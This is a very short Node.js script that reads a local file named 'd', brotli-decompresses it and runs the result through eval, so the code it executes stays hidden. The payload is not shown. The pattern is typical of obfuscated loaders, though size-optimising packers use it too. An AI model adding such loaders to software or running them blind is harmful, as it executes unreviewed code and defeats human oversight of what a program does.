let z=require('zlib')
let b=require("fs").readFileSync(__dirname+"/d")
eval(""+z.brotliDecompressSync(b))
